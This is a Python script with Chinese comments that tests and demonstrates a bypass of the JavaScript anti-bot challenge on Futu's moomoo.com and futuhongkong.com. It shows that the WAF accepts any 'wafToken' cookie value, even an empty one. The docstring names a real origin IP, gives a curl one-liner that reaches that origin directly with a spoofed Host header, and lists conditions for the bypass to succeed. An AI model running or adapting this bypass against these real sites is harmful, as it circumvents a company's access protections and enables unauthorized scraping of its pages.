#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Futu 网关族 JS 反爬挑战 —— 任意 wafToken Cookie 绕过验证矩阵

结论：WAF 只判 Cookie 键 wafToken 是否存在，不校验其值。
      任意值、甚至空值都能拿到真实页面。

已在两类入口实测同一判据：
  A) https://www.moomoo.com/community/profile/<user>   （挑战页 10882B → 真实页 343906B）
  B) https://www.futuhongkong.com （源站 124.156.145.233，Server: fgw_web_conn/1.2.0）
     （挑战页 10894B → 真实业务首页 423683B；无 IP 绑定要求）

前置条件（缺一不可）：
  1. A 面：出口 IP 与挑战页 JWT 里的 client_ip 一致 —— 挑战的下发和校验都绑 client_ip。
     换出口 IP 会重新掉回挑战页，这不是 token 无效。
     B 面（fgw_web_conn/1.2.0 源站）：本条未观察到 IP 绑定，直连源站 IP + Host 头即可。
  2. User-Agent 与获取挑战页时一致（建议固定 Chrome 130 / Windows）。
  3. 同一 URL、同一协议与端口（http 与 https 是两个面）。
  4. B 面需能直连源站 IP（--noproxy '*'；本机 DNS 若被 TUN 劫持成 198.18.x 先用 DoH 取真实 A）。

判据：
  - 不带 Cookie          → 200，约 10882/10894B，title=Document，正文含 a0_0x4c03 与
                           document.cookie='wafToken=scriptError';location.reload()
  - 带任意 wafToken=xxx  → 200，真实业务页（moomoo 约 343KB / futuhongkong 约 423KB）
  - 带 wafToken=（空值） → 同上（关键：这排除了「token 内容参与校验」）
  - 阴性对照 foo=bar     → 仍是挑战页（排除"任何 Cookie 都放行"）

用法：
  python waf_matrix.py --url https://www.moomoo.com/community/profile/<user> \
      [--proxy http://127.0.0.1:21104] [--delay 3]

  源站版（fgw_web_conn/1.2.0）等价 curl：
  curl.exe -sS -k --noproxy "*" -H "Host: www.futuhongkong.com" \
      -H "Cookie: wafToken=1" https://124.156.145.233/ -o real.bin -w "%{http_code} %{size_download}\n"

常见失败原因（全都没有绕过，不要误判为 token 值不对）：
  - 出口 IP 变了 → 永远挑战页（A 面）
  - UA 变了 → 挑战页死循环
  - 只发了空的 Cookie 头、没有 `wafToken=` 键 → 挑战页
  - 走 http 或换了 Host/端口 → 挑战页；跨协议重定向时 Cookie 不会自动带上
  - URL 本身 404 → 带 token 也是 404，此时与 WAF 无关
"""

import argparse
import re
import sys
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

CASES = [
    ("baseline_nocookie", None),
    ("wafToken=scriptError", "wafToken=scriptError"),
    ("wafToken=abcdef123456", "wafToken=abcdef123456"),
    ("wafToken=empty", "wafToken="),
    ("wafToken=anything_else", "wafToken=anything_else"),
    ("nocookie_again", None),   # 对照：排除 IP/UA 白名单导致，证明差异来自 Cookie
]


def classify(status, body):
    """返回 (字节数, 是否挑战页, title)"""
    is_challenge = ("a0_0x" in body) or ("wafToken=scriptError" in body and len(body) < 50000)
    m = re.search(r"<title>(.*?)</title>", body, re.S | re.I)
    title = (m.group(1).strip() if m else "")[:80]
    return len(body), is_challenge, title


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--proxy", default=None, help="如 http://127.0.0.1:21104")
    ap.add_argument("--delay", type=float, default=3.0, help="每条间隔，默认 3s")
    ap.add_argument("--timeout", type=float, default=30)
    args = ap.parse_args()

    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    sess = requests.Session()
    sess.headers.update({
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Connection": "keep-alive",
    })

    print("url   :", args.url)
    print("proxy :", args.proxy or "(direct)")
    print("ua    :", UA)
    print("-" * 100)
    print(f"{'case':<26}{'status':<8}{'bytes':<10}{'challenge':<12}title")

    results = {}
    for name, cookie in CASES:
        headers = {}
        if cookie is not None:
            headers["Cookie"] = cookie          # 注意：空值也要保留 "wafToken=" 这个键
        try:
            r = sess.get(args.url, headers=headers, proxies=proxies,
                         timeout=args.timeout, allow_redirects=True)
            size, chal, title = classify(r.status_code, r.text)
            results[name] = (r.status_code, size, chal, title)
            print(f"{name:<26}{r.status_code:<8}{size:<10}{str(chal):<12}{title}")
        except Exception as e:
            print(f"{name:<26}ERROR   {e}")
        time.sleep(args.delay)

    print("-" * 100)
    base = results.get("baseline_nocookie")
    again = results.get("nocookie_again")
    byp = [k for k, v in results.items() if v is not None and not v[2] and v[1] > 100000]

    if base and again and base[2] and again[2]:
        print("[OK] 两次 nocookie 都是挑战页 -> 不是 IP/UA 白名单导致")
    if byp:
        print(f"[BYPASS] 以下请求绕过了挑战并拿到真实页：{byp}")
        print("[结论] WAF 只校验 Cookie 键 wafToken 存在，不校验值；空值同样放行。")
        return 0
    print("[NO-BYPASS] 带 wafToken 仍为挑战页：先查出口 IP 是否与挑战 JWT client_ip 一致、UA 是否一致。")
    return 1


if __name__ == "__main__":
    sys.exit(main())